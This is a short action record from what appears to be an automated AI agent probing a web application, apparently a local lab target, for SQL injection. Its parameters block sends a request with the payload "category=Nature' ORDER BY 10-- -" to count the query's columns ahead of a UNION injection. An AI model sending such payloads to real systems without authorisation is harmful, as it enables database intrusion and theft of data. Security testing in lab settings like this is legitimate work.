# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 改用ORDER BY二分法定位原始查询列数

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若返回正常页面则列数\u003e=10，若报错则列数\u003c10","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"category=Nature' ORDER BY 10-- -","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"改用ORDER BY二分法定位原始查询列数","identifier":"sqli_order_by_col_detect","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

